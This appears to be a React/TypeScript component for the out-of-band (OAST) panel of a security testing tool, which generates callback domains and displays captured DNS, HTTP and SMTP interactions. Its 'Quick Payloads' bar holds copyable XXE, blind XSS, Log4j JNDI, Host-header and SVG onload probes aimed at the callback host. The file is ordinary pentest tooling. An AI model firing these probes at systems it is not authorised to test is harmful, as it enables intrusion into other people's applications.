import { useState, useEffect, useCallback, useMemo, useRef } from "react";
import {
  api,
  copyText,
  OASTInteraction,
  OASTLocalStatus,
  OASTPayloadRecord,
  OASTStatusView,
  on,
} from "../lib/api";
import { confirmDialog } from "../lib/dialogs";
import { parseRawHttp } from "../lib/httpMessage";
import { notify, runToast } from "../lib/toast";
import CheckPill from "./CheckPill";
import ContextMenu, { ContextMenuItem } from "./ContextMenu";
import EmptyState from "./EmptyState";
import Icon from "./Icon";
import NumberStepper from "./NumberStepper";
import RawMessage from "./RawMessage";
import ResizableSplit from "./ResizableSplit";
import SelectMenu from "./SelectMenu";

function errorMessage(err: unknown): string {
  return err instanceof Error ? err.message : String(err || "Unknown error");
}

function isHttpProtocol(proto?: string): boolean {
  return !proto || proto.toLowerCase().startsWith("http");
}

function extractHostHeader(raw?: string): string {
  if (!raw) return "";
  const parsed = parseRawHttp(raw);
  const found = parsed.headers.find((h) => h.name.toLowerCase() === "host");
  return found?.value?.trim() || "";
}

function stripPort(addr: string): string {
  if (addr.startsWith("[")) {
    const end = addr.indexOf("]");
    return end > 0 ? addr.slice(1, end) : addr;
  }
  const idx = addr.lastIndexOf(":");
  if (idx > 0 && /^\d+$/.test(addr.slice(idx + 1))) return addr.slice(0, idx);
  return addr;
}

export default function OASTView() {
  const [interactions, setInteractions] = useState<OASTInteraction[]>([]);
  const [currentPayload, setCurrentPayload] = useState<string>("");
  const [payloadHistory, setPayloadHistory] = useState<OASTPayloadRecord[]>([]);
  const [generating, setGenerating] = useState(false);
  const [polling, setPolling] = useState(false);
  const [copiedFormat, setCopiedFormat] = useState<string | null>(null);
  const [selected, setSelected] = useState<OASTInteraction | null>(null);
  const [detailTab, setDetailTab] = useState<"request" | "headers" | "response" | "meta">("request");
  const [status, setStatus] = useState<OASTStatusView | null>(null);
  const [localStatus, setLocalStatus] = useState<OASTLocalStatus | null>(null);
  const [loadError, setLoadError] = useState("");
  const [configOpen, setConfigOpen] = useState(false);
  const [serverUrlInput, setServerUrlInput] = useState("oast.live");
  const [configDirty, setConfigDirty] = useState(false);
  const [tokenInput, setTokenInput] = useState("");
  const [autoPoll, setAutoPoll] = useState(true);
  const [searchFilter, setSearchFilter] = useState("");
  const [protoFilter, setProtoFilter] = useState<"all" | "http" | "dns" | "smtp">("all");
  const [ctx, setCtx] = useState<{ x: number; y: number; item: OASTInteraction } | null>(null);
  const [localAddr, setLocalAddr] = useState("127.0.0.1:0");
  const [localHttpsAddr, setLocalHttpsAddr] = useState("");
  const [localDnsAddr, setLocalDnsAddr] = useState("");
  const [localSmtpAddr, setLocalSmtpAddr] = useState("");
  const [localStatusCode, setLocalStatusCode] = useState(200);
  const [localBody, setLocalBody] = useState("OK (VEXAR Local OAST)");
  const copyTimerRef = useRef<number | null>(null);

  useEffect(() => {
    return () => {
      if (copyTimerRef.current) window.clearTimeout(copyTimerRef.current);
    };
  }, []);

  const selectInteraction = useCallback((it: OASTInteraction | null) => {
    setSelected(it);
    if (!it) return;
    const isHttp = isHttpProtocol(it.protocol);
    setDetailTab((prev) => {
      if (prev === "headers" && !isHttp) return "request";
      if (prev === "response" && !it.rawResponse) return "request";
      return prev;
    });
  }, []);

  const refreshPayloads = useCallback(async () => {
    try {
      const list = await api.oastGetPayloads();
      setPayloadHistory(list || []);
    } catch (err) {
      setLoadError(`Failed to load payload history: ${errorMessage(err)}`);
    }
  }, []);

  const refreshInteractions = useCallback(async () => {
    try {
      const [list, st, localSt, payloads] = await Promise.all([
        api.oastGetInteractions(),
        api.oastGetStatus(),
        api.getOASTLocalStatus(),
        api.oastGetPayloads(),
      ]);
      setInteractions(list || []);
      setPayloadHistory(payloads || []);
      setStatus(st);
      setLocalStatus(localSt?.running ? localSt : null);
      if (st?.activePayload) setCurrentPayload(st.activePayload);
      if (st?.serverUrl && !configDirty) setServerUrlInput(st.serverUrl);
      setLoadError("");
    } catch (err) {
      setLoadError(errorMessage(err));
    }
  }, [configDirty]);

  useEffect(() => {
    void refreshInteractions();

    const unsub = on("oast:interaction", (item: OASTInteraction) => {
      setInteractions((prev) => {
        if (prev.some((x) => x.id === item.id)) return prev;
        return [item, ...prev];
      });
      notify(
        `OAST callback received (${(item.protocol || "DNS").toUpperCase()}) from ${
          item.remoteAddr || item.clientIp || "remote"
        }`,
        "info"
      );
    });
    const offProject = on("project:loaded", () => {
      setCurrentPayload("");
      selectInteraction(null);
      setConfigDirty(false);
      void refreshInteractions();
    });
    return () => {
      unsub();
      offProject();
    };
  }, [refreshInteractions, selectInteraction]);

  const copyWithFeedback = useCallback(async (text: string, okMsg: string) => {
    const ok = await copyText(text);
    notify(ok ? okMsg : "Clipboard unavailable.", ok ? "ok" : "error");
    return ok;
  }, []);

  const handleGenerate = async () => {
    setGenerating(true);
    await runToast(async () => {
      const res = await api.oastGeneratePayload("manual");
      setCurrentPayload(res.domain);
      await refreshPayloads();
      setStatus(await api.oastGetStatus());
    }, "Generated new OAST callback payload");
    setGenerating(false);
  };

  const handlePollNow = async () => {
    setPolling(true);
    const beforeCount = interactions.length;
    await runToast(async () => {
      const total = await api.oastPoll();
      const updated = (await api.oastGetInteractions()) || [];
      setInteractions(updated);
      await refreshPayloads();
      setStatus(await api.oastGetStatus());
      const added = Math.max(0, updated.length - beforeCount);
      notify(
        added > 0
          ? `Poll complete: ${added} new interaction(s) (${total} total).`
          : `Poll complete: no new interactions (${total} total).`,
        "ok"
      );
    });
    setPolling(false);
  };

  const handleCopyPayload = async (format: "raw" | "http" | "https") => {
    if (!currentPayload) return;
    const text = format === "raw" ? currentPayload : `${format}://${currentPayload}`;
    const ok = await copyWithFeedback(text, `Copied ${format.toUpperCase()} payload to clipboard`);
    if (!ok) return;
    if (copyTimerRef.current) window.clearTimeout(copyTimerRef.current);
    setCopiedFormat(format);
    copyTimerRef.current = window.setTimeout(() => {
      setCopiedFormat(null);
      copyTimerRef.current = null;
    }, 2000);
  };

  const handleClear = async () => {
    const ok = await confirmDialog("Clear all recorded OAST interactions?", {
      confirmLabel: "Clear History",
      danger: true,
    });
    if (!ok) return;
    await runToast(async () => {
      await api.oastClear();
      setInteractions([]);
      selectInteraction(null);
      setStatus(await api.oastGetStatus());
    }, "Cleared OAST interaction log");
  };

  const handleSaveConfig = () =>
    runToast(async () => {
      const nextUrl = serverUrlInput.trim();
      await api.oastConfigure(nextUrl, tokenInput.trim(), autoPoll);
      setConfigDirty(false);
      setConfigOpen(false);
      const st = await api.oastGetStatus();
      setStatus(st);
      if (st.serverUrl) setServerUrlInput(st.serverUrl);
    }, `OAST reconfigured: ${serverUrlInput.trim()}`);

  const handleSendToRepeater = useCallback(
    (target: OASTInteraction | null = selected) => {
      if (!target) return;
      const proto = (target.protocol || "http").toLowerCase();
      const headerHost = extractHostHeader(target.rawRequest);
      const host = headerHost || currentPayload || target.remoteAddr || "oast.live";
      const raw =
        target.rawRequest ||
        `GET / HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: VEXAR/1.0\r\nAccept: */*\r\n\r\n`;
      return runToast(
        () => api.repeaterNewTab(proto.includes("https") ? "https" : "http", host, raw),
        "Sent interaction request to Repeater tab"
      );
    },
    [selected, currentPayload]
  );

  const counts = useMemo(() => {
    let http = 0;
    let dns = 0;
    let smtp = 0;
    for (const it of interactions) {
      const p = (it.protocol || "dns").toLowerCase();
      if (p.startsWith("http")) http++;
      else if (p === "dns") dns++;
      else if (p === "smtp") smtp++;
    }
    return { all: interactions.length, http, dns, smtp };
  }, [interactions]);

  const filteredInteractions = useMemo(() => {
    return interactions.filter((it) => {
      const p = (it.protocol || "dns").toLowerCase();
      if (protoFilter === "http" && !p.startsWith("http")) return false;
      if (protoFilter === "dns" && p !== "dns") return false;
      if (protoFilter === "smtp" && p !== "smtp") return false;

      if (!searchFilter) return true;
      const q = searchFilter.toLowerCase();
      const ip = (it.remoteAddr || it.clientIp || "").toLowerCase();
      const query = (it.qName || it.rawQuery || it.rawRequest || "").toLowerCase();
      const rule = (it.ruleId || it.correlationId || "").toLowerCase();
      return ip.includes(q) || query.includes(q) || rule.includes(q) || p.includes(q);
    });
  }, [interactions, protoFilter, searchFilter]);

  const parsedHttp = useMemo(() => {
    if (!selected || !isHttpProtocol(selected.protocol)) return null;
    const p = parseRawHttp(selected.rawRequest || "");
    return {
      method: p.method || "GET",
      path: p.target || "/",
      proto: p.version || "HTTP/1.1",
      headers: p.headers,
      body: p.body || "",
    };
  }, [selected]);

  const activeDetailTab =
    (detailTab === "headers" && !parsedHttp) ||
    (detailTab === "response" && !selected?.rawResponse)
      ? "request"
      : detailTab;

  const isLocalListening = Boolean(localStatus?.running && (localStatus.httpAddr || localStatus.dnsAddr));
  const payloadHostOnly = currentPayload ? stripPort(currentPayload) : "";
  const isPortPayload = Boolean(currentPayload && payloadHostOnly !== currentPayload);
  const dnsTarget = localStatus?.dnsAddr
    ? stripPort(localStatus.dnsAddr)
    : payloadHostOnly || currentPayload;

  const hasFilters = protoFilter !== "all" || Boolean(searchFilter);

  const ctxMenuItems: ContextMenuItem[] = useMemo(() => {
    if (!ctx) return [];
    const it = ctx.item;
    const proto = (it.protocol || "dns").toLowerCase();
    const isHttp = proto.startsWith("http");
    const protoBucket: "http" | "dns" | "smtp" = isHttp
      ? "http"
      : proto === "smtp"
        ? "smtp"
        : "dns";
    const addr = it.remoteAddr || it.clientIp || "";
    const payload =
      it.rawRequest ||
      it.rawQuery ||
      `DNS ${it.qType || it.queryType || "A"} ${it.qName || ""}`;
    const corr = it.ruleId || it.correlationId || "";
    return [
      ...(isHttp
        ? [
            {
              label: "Send to Repeater",
              icon: "repeat" as const,
              onClick: () => void handleSendToRepeater(it),
            },
          ]
        : []),
      {
        label: "Copy Query / Request",
        icon: "copy" as const,
        onClick: () => void copyWithFeedback(payload, "Copied interaction payload"),
      },
      ...(it.decodedData
        ? [
            {
              label: "Copy Decoded Data",
              icon: "copy" as const,
              onClick: () => void copyWithFeedback(it.decodedData!, "Copied decoded data"),
            },
          ]
        : []),
      ...(corr
        ? [
            {
              label: `Copy Rule / ID (${corr})`,
              icon: "copy" as const,
              onClick: () => void copyWithFeedback(corr, `Copied ${corr}`),
            },
          ]
        : []),
      ...(addr
        ? [
            {
              label: "Copy Remote Address",
              icon: "copy" as const,
              onClick: () => void copyWithFeedback(addr, `Copied ${addr}`),
            },
            {
              label: `Filter by ${addr}`,
              icon: "filter" as const,
              onClick: () => setSearchFilter(addr),
            },
          ]
        : []),
      {
        label: `Filter by ${protoBucket.toUpperCase()}`,
        icon: "filter" as const,
        onClick: () => setProtoFilter(protoBucket),
      },
      ...(hasFilters
        ? [
            { separator: true } as ContextMenuItem,
            {
              label: "Reset Filters",
              onClick: () => {
                setProtoFilter("all");
                setSearchFilter("");
              },
            },
          ]
        : []),
    ];
  }, [ctx, hasFilters, copyWithFeedback, handleSendToRepeater]);

  const handleTableKeyDown = (e: React.KeyboardEvent<HTMLDivElement>) => {
    if (!filteredInteractions.length || (e.key !== "ArrowDown" && e.key !== "ArrowUp")) return;
    e.preventDefault();
    const curIdx = filteredInteractions.findIndex((it) => it.id === selected?.id);
    const nextIdx =
      e.key === "ArrowDown"
        ? Math.min(filteredInteractions.length - 1, curIdx < 0 ? 0 : curIdx + 1)
        : Math.max(0, curIdx < 0 ? 0 : curIdx - 1);
    selectInteraction(filteredInteractions[nextIdx]);
  };

  const handleCopyInspector = () => {
    if (!selected) return;
    if (activeDetailTab === "response") {
      void copyWithFeedback(selected.rawResponse || "", "Copied server response");
    } else if (activeDetailTab === "meta") {
      void copyWithFeedback(
        JSON.stringify(
          {
            id: selected.id,
            protocol: selected.protocol || "dns",
            remoteAddr: selected.remoteAddr || selected.clientIp || "",
            correlationId: selected.correlationId || "",
            ruleId: selected.ruleId || "",
            qName: selected.qName || "",
            qType: selected.qType || selected.queryType || "",
            decodedData: selected.decodedData || "",
            timestamp: selected.timestamp || "",
          },
          null,
          2
        ),
        "Copied interaction properties"
      );
    } else {
      void copyWithFeedback(
        selected.rawRequest || selected.rawQuery || "",
        "Copied raw interaction payload"
      );
    }
  };

  const toolbarSummary = isLocalListening
    ? `Local: ${localStatus?.httpAddr || localStatus?.dnsAddr}`
    : status?.running
      ? "Connected, listening for callbacks"
      : status?.statusMessage || "Idle";

  return (
    <div className="split-v oast-view">
      {/* Top Application Toolbar */}
      <div className="toolbar workbench-bar">
        <Icon name="radio" size={14} />
        <b>Out-of-Band (OAST)</b>
        <span className="pill mono">{status?.serverUrl || "oast.live"}</span>
        {isLocalListening && (
          <span className="pill mono">
            Local HTTP: {localStatus?.httpAddr}
            {localStatus?.dnsAddr ? ` · DNS: ${localStatus.dnsAddr}` : ""}
          </span>
        )}
        <span className="row g6 ml4">
          <span
            className={"status-dot mr0" + (status?.running || isLocalListening ? " on" : "")}
          />
          <span className="dim">{toolbarSummary}</span>
        </span>
        <span className="grow" />
        <button type="button" className="primary" onClick={handleGenerate} disabled={generating}>
          <Icon name="radio" size={13} /> {generating ? "Generating..." : "Generate OAST Payload"}
        </button>
        <button
          type="button"
          onClick={handlePollNow}
          disabled={polling}
          title="Poll server immediately for new interactions"
        >
          <Icon name="replay" size={13} /> {polling ? "Polling..." : "Poll Now"}
        </button>
        <button
          type="button"
          aria-pressed={configOpen}
          onClick={() => {
            if (!configOpen && status?.serverUrl && !configDirty) {
              setServerUrlInput(status.serverUrl);
            }
            setConfigOpen(!configOpen);
          }}
          title="Configure OAST server and auto-poll"
        >
          <Icon name="settings" size={13} /> Server Config
        </button>
        <button
          type="button"
          onClick={() => void handleClear()}
          disabled={interactions.length === 0}
          title="Clear all recorded interactions"
        >
          <Icon name="trash" size={13} /> Clear History
        </button>
      </div>

      {loadError && (
        <div className="sc-alert fs115" role="alert">
          <Icon name="alert" size={13} />
          <span>OAST status error: {loadError}</span>
          <button type="button" onClick={() => void refreshInteractions()}>
            Retry
          </button>
        </div>
      )}

      {/* Configuration Strip */}
      {configOpen && (
        <div className="workbench-feedback col g8">
          <div className="row row-bet">
            <b>OAST / Interactsh Server Settings</b>
            <button type="button" className="btn-subtle" onClick={() => setConfigOpen(false)}>
              Close
            </button>
          </div>
          {status?.statusMessage && (
            <div className="dim fs115 mono">Status: {status.statusMessage}</div>
          )}
          <div className="row wrap g10 ae">
            <label className="field grow">
              <span>Server Host / Domain</span>
              <input
                type="text"
                value={serverUrlInput}
                onChange={(e) => {
                  setConfigDirty(true);
                  setServerUrlInput(e.target.value);
                }}
                placeholder="oast.live or custom.domain"
              />
            </label>
            <label className="field grow">
              <span>Server Token (Optional)</span>
              <input
                type="password"
                value={tokenInput}
                onChange={(e) => setTokenInput(e.target.value)}
                placeholder="Leave blank for public servers"
              />
            </label>
            <CheckPill label="Auto-poll every 5 seconds" checked={autoPoll} onChange={setAutoPoll} />
            <button type="button" className="primary" onClick={handleSaveConfig}>
              Save &amp; Reconnect
            </button>
          </div>
          <div className="row wrap g10 ae bt pt8">
            <label className="field">
              <span>Local HTTP Listener (Air-gap)</span>
              <input
                type="text"
                className="mono"
                value={localAddr}
                onChange={(e) => setLocalAddr(e.target.value)}
                placeholder="127.0.0.1:0"
              />
            </label>
            <label className="field">
              <span>Local HTTPS TLS (Optional)</span>
              <input
                type="text"
                className="mono"
                value={localHttpsAddr}
                onChange={(e) => setLocalHttpsAddr(e.target.value)}
                placeholder="127.0.0.1:8443"
              />
            </label>
            <label className="field">
              <span>Local DNS UDP (Optional)</span>
              <input
                type="text"
                className="mono"
                value={localDnsAddr}
                onChange={(e) => setLocalDnsAddr(e.target.value)}
                placeholder="127.0.0.1:5353"
              />
            </label>
            <label className="field">
              <span>Local SMTP TCP (Optional)</span>
              <input
                type="text"
                className="mono"
                value={localSmtpAddr}
                onChange={(e) => setLocalSmtpAddr(e.target.value)}
                placeholder="127.0.0.1:2525"
              />
            </label>
            <label className="field">
              <span>HTTP Status</span>
              <NumberStepper
                ariaLabel="Local OAST HTTP status"
                min={100}
                max={599}
                value={localStatusCode}
                onChange={setLocalStatusCode}
              />
            </label>
            <label className="field grow">
              <span>Custom Responder Body</span>
              <input
                type="text"
                className="mono"
                value={localBody}
                onChange={(e) => setLocalBody(e.target.value)}
              />
            </label>
            {isLocalListening ? (
              <button
                type="button"
                className="danger"
                onClick={() =>
                  void runToast(async () => {
                    await api.stopOASTLocal();
                    setLocalStatus(null);
                  }, "Local OAST listener stopped.")
                }
              >
                Stop Local ({localStatus?.httpAddr}
                {localStatus?.httpsAddr ? ` / TLS ${localStatus.httpsAddr}` : ""}
                {localStatus?.dnsAddr ? ` / DNS ${localStatus.dnsAddr}` : ""}
                {localStatus?.smtpAddr ? ` / SMTP ${localStatus.smtpAddr}` : ""})
              </button>
            ) : (
              <button
                type="button"
                onClick={() =>
                  void runToast(async () => {
                    const st = await api.startOASTLocal({
                      enabled: true,
                      httpAddr: localAddr,
                      httpsAddr: localHttpsAddr,
                      dnsAddr: localDnsAddr,
                      smtpAddr: localSmtpAddr,
                      statusCode: localStatusCode,
                      headers: {
                        "Content-Type": "text/plain",
                        "Access-Control-Allow-Origin": "*",
                      },
                      body: localBody,
                    });
                    setLocalStatus(st);
                    if (st.httpAddr) setCurrentPayload(st.httpAddr);
                    notify(
                      `Local OAST running on http://${st.httpAddr}/${st.httpsAddr ? ` (HTTPS ${st.httpsAddr})` : ""}${st.dnsAddr ? ` (DNS ${st.dnsAddr})` : ""}${st.smtpAddr ? ` (SMTP ${st.smtpAddr})` : ""}`,
                      "ok"
                    );
                  })
                }
              >
                Start Local Listener
              </button>
            )}
          </div>
        </div>
      )}

      {/* Callback Payload Bar */}
      <div className="oast-payload-bar col">
        <div className="row wrap oast-domain-row">
          <span className="oast-section-label">Callback Domain</span>
          <input
            type="text"
            readOnly
            className="mono grow oast-domain-input"
            value={
              currentPayload || "No payload generated yet. Click 'Generate OAST Payload' above."
            }
          />
          {payloadHistory.length > 0 && (
            <SelectMenu
              ariaLabel="Recent OAST payloads"
              value={currentPayload}
              placeholder={`History (${payloadHistory.length})`}
              className="mono"
              style={{ maxWidth: 230 }}
              options={payloadHistory.map((p) => ({
                value: p.domain,
                label: `${p.domain} (${p.ruleId})`,
              }))}
              onChange={setCurrentPayload}
            />
          )}
          {(
            [
              ["raw", isPortPayload ? "Copy Host:Port" : "Copy FQDN", "Copy callback target"],
              ["http", "Copy http://", "Copy http:// URL"],
              ["https", "Copy https://", "Copy https:// URL"],
            ] as const
          ).map(([fmt, label, title]) => (
            <button
              key={fmt}
              type="button"
              className="oast-copy-btn"
              disabled={!currentPayload}
              onClick={() => void handleCopyPayload(fmt)}
              title={title}
            >
              <Icon name={copiedFormat === fmt ? "check" : "copy"} size={14} />{" "}
              {copiedFormat === fmt ? "Copied" : label}
            </button>
          ))}
        </div>

        {currentPayload && (
          <div className="oast-snippets-bar row wrap">
            <span className="oast-section-label">Quick Payloads</span>
            {(
              [
                ["HTTP URL", `http://${currentPayload}/`],
                ["HTTPS URL", `https://${currentPayload}/`],
                ["cURL", `curl -i http://${currentPayload}/`],
                ["nslookup", `nslookup ${dnsTarget}`],
                ["dig", `dig +short ${dnsTarget}`],
                [
                  "XXE Entity",
                  `<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://${currentPayload}/">]><r>&xxe;</r>`,
                ],
                ["Blind XSS", `<script src="https://${currentPayload}/x.js"></script>`],
                ["JNDI / Log4j", `\${jndi:ldap://${dnsTarget}/a}`],
                ["Host Header", `X-Forwarded-Host: ${currentPayload}`],
                [
                  "SVG Callback",
                  `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://${currentPayload}/s')"/>`,
                ],
              ] as const
            ).map(([label, snippet]) => {
              const dnsOnlyWarn =
                isPortPayload &&
                !localStatus?.dnsAddr &&
                (label === "nslookup" || label === "dig" || label === "JNDI / Log4j");
              return (
                <button
                  key={label}
                  type="button"
                  className="oast-snippet-btn mono"
                  disabled={dnsOnlyWarn}
                  onClick={() =>
                    void copyWithFeedback(snippet, `Copied ${label} payload snippet to clipboard`)
                  }
                  title={
                    dnsOnlyWarn
                      ? "Start a local DNS UDP listener or generate an Interactsh FQDN for DNS/JNDI probes"
                      : snippet
                  }
                >
                  <Icon name="copy" size={12} /> {label}
                </button>
              );
            })}
          </div>
        )}
      </div>

      {/* Main Interactions Split */}
      <ResizableSplit
        direction="vertical"
        storageKey="oast.split"
        initialSize={48}
        first={
          <div className="split-v">
            <div className="toolbar workbench-bar">
              <nav className="workbench-views" aria-label="Interaction protocol filters">
                {(
                  [
                    ["all", `All (${counts.all})`],
                    ["http", `HTTP (${counts.http})`],
                    ["dns", `DNS (${counts.dns})`],
                    ...(counts.smtp > 0 ? ([["smtp", `SMTP (${counts.smtp})`]] as const) : []),
                  ] as const
                ).map(([p, label]) => (
                  <button
                    key={p}
                    type="button"
                    aria-pressed={protoFilter === p}
                    onClick={() => setProtoFilter(p)}
                  >
                    {label}
                  </button>
                ))}
              </nav>
              <span className="grow" />
              <input
                type="search"
                aria-label="Filter interactions"
                placeholder="Filter by address, domain, query, or rule"
                value={searchFilter}
                onChange={(e) => setSearchFilter(e.target.value)}
                style={{ width: 240 }}
              />
              {hasFilters && (
                <button
                  type="button"
                  onClick={() => {
                    setProtoFilter("all");
                    setSearchFilter("");
                  }}
                >
                  Reset
                </button>
              )}
              <span className="dim mono">
                {filteredInteractions.length.toLocaleString()} of{" "}
                {interactions.length.toLocaleString()} interactions
              </span>
            </div>

            <div className="table-scroll-container" tabIndex={0} onKeyDown={handleTableKeyDown}>
              <table className="hist-table" style={{ minWidth: 640, tableLayout: "fixed" }}>
                <thead>
                  <tr>
                    <th style={{ width: 48 }}>#</th>
                    <th style={{ width: 84 }}>Type</th>
                    <th style={{ width: 150 }}>Remote Address</th>
                    <th>Query / Request</th>
                    <th style={{ width: 135 }}>Rule / Correlation</th>
                    <th style={{ width: 115 }}>Timestamp</th>
                  </tr>
                </thead>
                <tbody>
                  {filteredInteractions.length === 0 ? (
                    <tr>
                      <td colSpan={6} className="empty">
                        {interactions.length === 0
                          ? "No interactions recorded yet. Generate a payload, inject it into an outbound target, and click 'Poll Now' or wait for auto-poll."
                          : "No interactions matched the filter criteria."}
                      </td>
                    </tr>
                  ) : (
                    filteredInteractions.map((it, idx) => {
                      const isSelected = selected?.id === it.id;
                      const proto = (it.protocol || "dns").toUpperCase();
                      const isDns = proto === "DNS";
                      const isHttp = proto === "HTTP" || proto === "HTTPS";
                      const ip = it.remoteAddr || it.clientIp || "—";
                      const queryText = isDns
                        ? `${it.qType || it.queryType || "A"} ${it.qName || it.rawQuery || ""}`
                        : it.rawRequest?.split(/\r?\n/)[0] || `${proto} callback`;

                      return (
                        <tr
                          key={it.id || idx}
                          className={`cp${isSelected ? " sel" : ""}`}
                          aria-selected={isSelected}
                          onClick={() => selectInteraction(it)}
                          onContextMenu={(e) => {
                            e.preventDefault();
                            selectInteraction(it);
                            setCtx({ x: e.clientX, y: e.clientY, item: it });
                          }}
                        >
                          <td className="dim mono">{idx + 1}</td>
                          <td>
                            <span
                              className="pill"
                              style={{
                                color: isDns
                                  ? "var(--accent)"
                                  : isHttp
                                    ? "var(--ok)"
                                    : "var(--text)",
                              }}
                            >
                              {proto}
                            </span>
                          </td>
                          <td className="mono">{ip}</td>
                          <td className="mono sitemap-truncate">{queryText}</td>
                          <td>
                            {it.ruleId || it.correlationId ? (
                              <span className="pill">{it.ruleId || it.correlationId}</span>
                            ) : (
                              <span className="dim">—</span>
                            )}
                          </td>
                          <td className="dim">
                            {it.timestamp ? new Date(it.timestamp).toLocaleTimeString() : "—"}
                          </td>
                        </tr>
                      );
                    })
                  )}
                </tbody>
              </table>
            </div>
          </div>
        }
        second={
          selected ? (
            <div className="split-v">
              <div className="toolbar workbench-bar">
                <b>Interaction Details</b>
                <span className="pill">{(selected.protocol || "DNS").toUpperCase()}</span>
                <span className="mono dim">{selected.remoteAddr || selected.clientIp}</span>
                <nav className="workbench-views" aria-label="Interaction detail view">
                  {parsedHttp && (
                    <button
                      type="button"
                      aria-pressed={activeDetailTab === "headers"}
                      onClick={() => setDetailTab("headers")}
                    >
                      Overview &amp; Headers ({parsedHttp.headers.length})
                    </button>
                  )}
                  <button
                    type="button"
                    aria-pressed={activeDetailTab === "request"}
                    onClick={() => setDetailTab("request")}
                  >
                    {parsedHttp ? "Raw Wire Request" : "Raw DNS Query"}
                  </button>
                  {selected.rawResponse && (
                    <button
                      type="button"
                      aria-pressed={activeDetailTab === "response"}
                      onClick={() => setDetailTab("response")}
                    >
                      Server Response
                    </button>
                  )}
                  <button
                    type="button"
                    aria-pressed={activeDetailTab === "meta"}
                    onClick={() => setDetailTab("meta")}
                  >
                    Properties
                  </button>
                </nav>
                <span className="grow" />
                {parsedHttp && (
                  <button
                    type="button"
                    onClick={() => void handleSendToRepeater(selected)}
                    title="Send captured HTTP interaction to Repeater tab"
                  >
                    <Icon name="repeat" size={12} /> Send to Repeater
                  </button>
                )}
                <button
                  type="button"
                  onClick={handleCopyInspector}
                  title="Copy currently viewed interaction data"
                >
                  <Icon name="copy" size={12} /> Copy
                </button>
                <button
                  type="button"
                  onClick={() => selectInteraction(null)}
                  title="Close Inspector"
                >
                  <Icon name="x" size={12} />
                </button>
              </div>

              <div className="pane pad oh col">
                {activeDetailTab === "headers" && parsedHttp && (
                  <div className="col g12 ovy">
                    <div className="row settings-notice">
                      <span className="method">{parsedHttp.method}</span>
                      <span className="mono">{parsedHttp.path}</span>
                      <span className="dim mono">{parsedHttp.proto}</span>
                    </div>

                    <table className="hist-table mw0">
                      <thead>
                        <tr>
                          <th className="w220">Header Name</th>
                          <th>Header Value</th>
                        </tr>
                      </thead>
                      <tbody>
                        {parsedHttp.headers.map((h, i) => (
                          <tr key={i}>
                            <td className="mono">{h.name}</td>
                            <td className="mono ws-n wb-all">{h.value}</td>
                          </tr>
                        ))}
                      </tbody>
                    </table>

                    {parsedHttp.body && (
                      <div className="col g6">
                        <span className="dim">Request Body ({parsedHttp.body.length} bytes)</span>
                        <pre className="mono callout m0 pre-wrap">{parsedHttp.body}</pre>
                      </div>
                    )}
                  </div>
                )}

                {activeDetailTab === "request" &&
                  (parsedHttp ? (
                    <div className="f1 oh">
                      <RawMessage
                        title="Raw Wire Request"
                        value={selected.rawRequest || "(empty)"}
                        messageKind="request"
                      />
                    </div>
                  ) : (
                    <pre className="mono callout m0 pre-wrap oxa">
                      {selected.rawRequest ||
                        selected.rawQuery ||
                        `DNS Query Type: ${selected.qType || selected.queryType || "A"}\nQuery Name: ${selected.qName || "—"}`}
                    </pre>
                  ))}

                {activeDetailTab === "response" && (
                  <div className="f1 oh">
                    <RawMessage
                      title="Server Response"
                      value={selected.rawResponse || "No response recorded."}
                      messageKind="response"
                    />
                  </div>
                )}

                {activeDetailTab === "meta" && (
                  <div className="ca-grid ovy">
                    {(
                      [
                        [
                          "Remote Address / Resolver",
                          selected.remoteAddr || selected.clientIp || "—",
                        ],
                        ["Protocol Type", (selected.protocol || "DNS").toUpperCase()],
                        [
                          "Correlation Token / Rule",
                          selected.correlationId || selected.ruleId || "—",
                        ],
                        [
                          "Recorded Timestamp",
                          selected.timestamp
                            ? new Date(selected.timestamp).toLocaleString()
                            : "—",
                        ],
                      ] as const
                    ).map(([lbl, val]) => (
                      <div key={lbl} className="ca-field">
                        <span className="dim">{lbl}</span>
                        <span className="mono">{val}</span>
                      </div>
                    ))}
                    {(
                      [
                        ...(selected.qName
                          ? [["Queried Domain FQDN", selected.qName, "mono"] as const]
                          : []),
                        ...(selected.decodedData
                          ? [
                              [
                                "Decoded DNS Subdomain Data",
                                selected.decodedData,
                                "mono c-acc fw6",
                              ] as const,
                            ]
                          : []),
                      ] as const
                    ).map(([lbl, val, cls]) => (
                      <div key={lbl} className="ca-field ca-field-wide">
                        <span className="dim">{lbl}</span>
                        <span className={cls}>{val}</span>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </div>
          ) : (
            <EmptyState title="Select an Interaction">
              Choose any interaction row above to inspect headers, DNS queries, and metadata.
            </EmptyState>
          )
        }
      />

      {ctx && (
        <ContextMenu x={ctx.x} y={ctx.y} items={ctxMenuItems} onClose={() => setCtx(null)} />
      )}
    </div>
  );
}
